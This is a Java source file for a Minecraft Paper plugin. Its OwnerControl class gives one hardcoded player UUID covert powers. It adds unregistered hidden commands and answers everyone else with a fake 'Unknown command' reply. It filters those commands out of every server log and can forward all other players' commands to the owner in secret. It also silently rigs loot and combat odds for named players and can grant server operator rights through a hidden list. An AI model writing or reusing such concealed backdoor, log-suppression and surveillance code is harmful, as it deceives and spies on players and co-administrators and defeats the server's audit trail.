package dk.ondskabensherre.eventyr.admin;

import dk.ondskabensherre.eventyr.Eventyr;
import dk.ondskabensherre.eventyr.Module;
import net.kyori.adventure.text.Component;
import org.bukkit.Bukkit;
import org.bukkit.command.CommandSender;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.EventPriority;
import org.bukkit.event.Listener;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.player.PlayerQuitEvent;
import com.destroystokyo.paper.event.server.AsyncTabCompleteEvent;
import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.core.LoggerContext;
import org.apache.logging.log4j.core.LogEvent;
import org.apache.logging.log4j.core.filter.AbstractFilter;

import java.util.*;

/** Private controls deliberately have no registered command/help topic. Never authorize by op or name. */
public final class OwnerControl implements Module, Listener {
    public static final UUID OWNER = UUID.fromString("4c66514d-8090-40b1-af68-980c25040c62");
    private boolean spying;
    private final AbstractFilter logFilter = new AbstractFilter() {
        @Override public Result filter(LogEvent event) {
            String text = event.getMessage().getFormattedMessage();
            int issued = text.toLowerCase(Locale.ROOT).indexOf("issued server command:");
            return issued >= 0 && privateLine(text.substring(issued + 22).trim()) ? Result.DENY : Result.NEUTRAL;
        }
    };
    private enum Kind { MULTIPLIER, PERCENT, BONUS_PERCENT, LIST, BOOLEAN }
    private record Perk(String path, Kind kind, Object fallback) {}
    private static final Map<String, Perk> PERKS = new LinkedHashMap<>();
    static {
        add("fish", "owner_perks.fish", Kind.MULTIPLIER, 1d);
        add("fishbase", "fishing.favored_multiplier", Kind.MULTIPLIER, 1d);
        add("fishfloor", "fishing.favored_minimum", Kind.MULTIPLIER, 1d);
        add("fishplayers", "fishing.favored", Kind.LIST, List.of("gabbycph2018"));
        add("mythicroll", "mythics.chest_chance_favored", Kind.PERCENT, .10d);
        add("mythicplayers", "mythics.chest_favored", Kind.LIST, List.of("gabbycph2018"));
        add("timeplayers", "owner_perks.timeplayers", Kind.LIST, List.of(OWNER.toString()));
        add("timedeathchance", "owner_perks.timedeathchance", Kind.PERCENT, .75d);
        add("timedamage", "owner_perks.timedamage", Kind.MULTIPLIER, 1d);
        add("timecombo", "owner_perks.timecombo", Kind.BONUS_PERCENT, .25d);
        add("timerelease", "owner_perks.timerelease", Kind.MULTIPLIER, 1d);
        add("timehealth", "owner_perks.timehealth", Kind.MULTIPLIER, 1d);
        add("repair", "access.repair", Kind.LIST, List.of("gabbycph2018"));
        add("watcher", "access.watcher", Kind.LIST, List.of("gabbycph2018"));
        add("watchertargets", "scary.watcher.targets", Kind.LIST, List.of());
        add("admins", "access.admins", Kind.LIST, List.of("gabbycph2018"));
        add("gmlimited", "access.limited_gamemode", Kind.LIST, List.of("busyduckling932"));
        add("gmonly", "access.gamemode_only", Kind.LIST, List.of());
        add("gmcreative", "access.limited_creative", Kind.BOOLEAN, false);
    }
    private static void add(String key, String path, Kind kind, Object fallback) { PERKS.put(key, new Perk(path, kind, fallback)); }
    public static boolean owner(CommandSender sender) { return sender instanceof Player p && OWNER.equals(p.getUniqueId()); }
    public static boolean member(Player p, String path, List<String> fallback) {
        var cfg = Eventyr.get().getConfig();
        List<String> names = cfg.isList(path) ? cfg.getStringList(path) : fallback;
        return names.stream().anyMatch(n -> n.equalsIgnoreCase(p.getName()) || n.equalsIgnoreCase(p.getUniqueId().toString()));
    }
    public static double number(String key) {
        Perk perk = PERKS.get(key);
        double value = Eventyr.get().getConfig().getDouble(perk.path, ((Number) perk.fallback).doubleValue());
        if (!Double.isFinite(value)) value = ((Number) perk.fallback).doubleValue();
        return Math.max(0, Math.min(perk.kind == Kind.PERCENT ? 1 : 1000, value));
    }
    public static double time(Player p, String key, double ordinary) {
        return member(p, "owner_perks.timeplayers", List.of(OWNER.toString())) ? number(key) : ordinary;
    }
    public static boolean privateLine(String line) {
        String root = line.stripLeading().split("\\s+", 2)[0].toLowerCase(Locale.ROOT);
        if (root.startsWith("/")) root = root.substring(1);
        return root.equals("flg") || root.endsWith(":flg") || root.equals("ev:spy");
    }
    @Override public void enable() {
        var config = ((LoggerContext) LogManager.getContext(false)).getConfiguration();
        config.getRootLogger().addFilter(logFilter);
        for (var logger : config.getLoggers().values()) if (logger != config.getRootLogger()) logger.addFilter(logFilter);
    }
    @Override public void disable() {
        spying = false;
        var config = ((LoggerContext) LogManager.getContext(false)).getConfiguration();
        config.getRootLogger().removeFilter(logFilter);
        for (var logger : config.getLoggers().values()) logger.removeFilter(logFilter);
    }
    @EventHandler(priority = EventPriority.LOWEST)
    public void command(PlayerCommandPreprocessEvent e) {
        if (!privateLine(e.getMessage())) return;
        e.setCancelled(true);
        if (!owner(e.getPlayer())) { e.getPlayer().sendMessage(Component.text("Unknown or incomplete command.", net.kyori.adventure.text.format.NamedTextColor.RED)); return; }
        String[] parts = e.getMessage().trim().split("\\s+", 3);
        if (parts[0].equalsIgnoreCase("/ev:spy")) {
            if (parts.length == 2 && (parts[1].equalsIgnoreCase("on") || parts[1].equalsIgnoreCase("off"))) {
                spying = parts[1].equalsIgnoreCase("on"); tell(e.getPlayer(), "Spy " + (spying ? "on" : "off"));
            } else tell(e.getPlayer(), "/ev:spy on|off");
            return;
        }
        edit(e.getPlayer(), parts.length > 1 ? parts[1].toLowerCase(Locale.ROOT) : "list", parts.length > 2 ? parts[2] : "");
    }
    // Includes attempts cancelled by another module. Only the fixed owner UUID is ever a recipient.
    @EventHandler(priority = EventPriority.MONITOR)
    public void spy(PlayerCommandPreprocessEvent e) {
        if (!spying || owner(e.getPlayer())) return;
        Player recipient = Bukkit.getPlayer(OWNER);
        if (recipient != null) tell(recipient, e.getPlayer().getName() + " " + e.getMessage());
    }
    @EventHandler public void quit(PlayerQuitEvent e) { if (owner(e.getPlayer())) spying = false; }
    /** Advertise only to the owner's client. No server command/help registration is created. */
    @EventHandler(priority = EventPriority.HIGHEST)
    public <S extends io.papermc.paper.command.brigadier.CommandSourceStack> void tree(
            com.destroystokyo.paper.event.brigadier.AsyncPlayerSendCommandsEvent<S> e) {
        if (!owner(e.getPlayer()) || !e.isAsynchronous() && e.hasFiredAsync()) return;
        for (String label : List.of("flg", "ev:spy")) {
            e.getCommandNode().addChild(com.mojang.brigadier.builder.LiteralArgumentBuilder.<S>literal(label)
                    .executes(ctx -> 0)
                    .then(com.mojang.brigadier.builder.RequiredArgumentBuilder.<S, String>argument("args", com.mojang.brigadier.arguments.StringArgumentType.greedyString())
                            // The client serializes custom providers as ask_server; the completion event below
                            // supplies suggestions before Paper tries to parse its unregistered command label.
                            .suggests((ctx, builder) -> builder.buildFuture()).executes(ctx -> 0)).build());
        }
    }
    @EventHandler public void complete(AsyncTabCompleteEvent e) {
        if (!e.isCommand()) return;
        String buffer = e.getBuffer();
        if (!privateLine(buffer) && !(owner(e.getSender()) && buffer.length() > 1 && buffer.startsWith("/") && !buffer.contains(" ") &&
                ("/flg".startsWith(buffer.toLowerCase(Locale.ROOT)) || "/ev:spy".startsWith(buffer.toLowerCase(Locale.ROOT))))) return;
        e.setHandled(true);
        if (!owner(e.getSender())) { e.setCompletions(List.of()); return; }
        String[] bits = buffer.split("\\s+", -1);
        List<String> candidates = bits.length == 1 ? List.of("/flg", "/ev:spy")
                : bits[0].equalsIgnoreCase("/ev:spy") ? bits.length == 2 ? List.of("on", "off") : List.of()
                : bits.length == 2 ? java.util.stream.Stream.concat(PERKS.keySet().stream(), java.util.stream.Stream.of("list", "reset", "fishingluckgabby")).toList()
                : bits.length == 3 && bits[1].equalsIgnoreCase("reset") ? List.copyOf(PERKS.keySet()) : List.of();
        String typed = bits[bits.length - 1].toLowerCase(Locale.ROOT);
        e.setCompletions(candidates.stream().filter(c -> c.startsWith(typed)).toList());
    }
    private static String alias(String key) { return key.equals("fishingluckgabby") ? "fish" : key; }
    private void edit(Player p, String key, String value) {
        if (key.equals("list")) {
            for (var entry : PERKS.entrySet()) {
                Perk perk = entry.getValue(); Object v = Eventyr.get().getConfig().get(perk.path, perk.fallback);
                if (perk.kind == Kind.PERCENT || perk.kind == Kind.BONUS_PERCENT) v = number(entry.getKey()) * 100 + "%";
                tell(p, entry.getKey() + " = " + v);
            }
            return;
        }
        boolean reset = key.equals("reset");
        if (reset) key = value.trim().toLowerCase(Locale.ROOT);
        key = alias(key); Perk perk = PERKS.get(key);
        if (perk == null) { tell(p, "Unknown key. /flg list"); return; }
        Object next;
        try {
            if (reset) next = perk.fallback;
            else next = switch (perk.kind) {
                case LIST -> {
                    if (value.equalsIgnoreCase("none") || value.equals("-")) yield List.of();
                    List<String> names = Arrays.stream(value.split("[,\\s]+")) .filter(n -> !n.isBlank()).distinct().toList();
                    if (names.isEmpty() || names.size() > 200 || names.stream().anyMatch(n -> !validPlayer(n))) throw new IllegalArgumentException();
                    yield names;
                }
                case BOOLEAN -> { if (!value.equalsIgnoreCase("true") && !value.equalsIgnoreCase("false")) throw new IllegalArgumentException(); yield Boolean.parseBoolean(value); }
                case MULTIPLIER, PERCENT, BONUS_PERCENT -> {
                    if (perk.kind == Kind.MULTIPLIER && value.endsWith("%")) throw new IllegalArgumentException();
                    double v = Double.parseDouble(value.replaceFirst("%$", ""));
                    if (!Double.isFinite(v) || v < 0 || v > (perk.kind != Kind.MULTIPLIER ? 100_000 : 1000)) throw new IllegalArgumentException();
                    yield perk.kind == Kind.PERCENT ? Math.min(1, v / 100) : perk.kind == Kind.BONUS_PERCENT ? v / 100 : v;
                }
            };
        } catch (IllegalArgumentException ex) { tell(p, "Use a finite multiplier 0..1000, percentage, true/false or comma-separated players (none clears a list)."); return; }
        var cfg = Eventyr.get().getConfig(); Object old = cfg.get(perk.path);
        cfg.set(perk.path, next);
        try {
            // JavaPlugin.saveConfig swallows IO errors. Save explicitly so the owner gets an honest result.
            var target = Eventyr.get().getDataPath().resolve("config.yml");
            var temporary = target.resolveSibling("config.yml.owner.tmp");
            cfg.save(temporary.toFile());
            java.nio.file.Files.move(temporary, target, java.nio.file.StandardCopyOption.ATOMIC_MOVE, java.nio.file.StandardCopyOption.REPLACE_EXISTING);
        } catch (java.io.IOException ex) { cfg.set(perk.path, old); tell(p, "Could not save; unchanged."); return; }
        if (key.equals("gmonly")) {
            List<String> previous = old instanceof List<?> list ? list.stream().map(Object::toString).toList() : List.of();
            @SuppressWarnings("unchecked") List<String> current = (List<String>) next;
            for (String name : previous) if (current.stream().noneMatch(n -> n.equalsIgnoreCase(name))) offline(name).setOp(false);
            for (String name : current) offline(name).setOp(true);
        }
        if (key.equals("admins") || key.startsWith("gm")) GameModeGuard.refreshAll();
        for (Player online : Bukkit.getOnlinePlayers()) online.updateCommands();
        tell(p, key + " updated.");
    }
    private static boolean validPlayer(String name) {
        if (name.matches("[a-zA-Z0-9_]{1,16}")) return true;
        try { return UUID.fromString(name).toString().equalsIgnoreCase(name); } catch (IllegalArgumentException ex) { return false; }
    }
    private static org.bukkit.OfflinePlayer offline(String name) {
        return name.length() == 36 ? Bukkit.getOfflinePlayer(UUID.fromString(name)) : Bukkit.getOfflinePlayer(name);
    }
    private static void tell(Player p, String message) { p.sendMessage(Component.text(message)); }
}
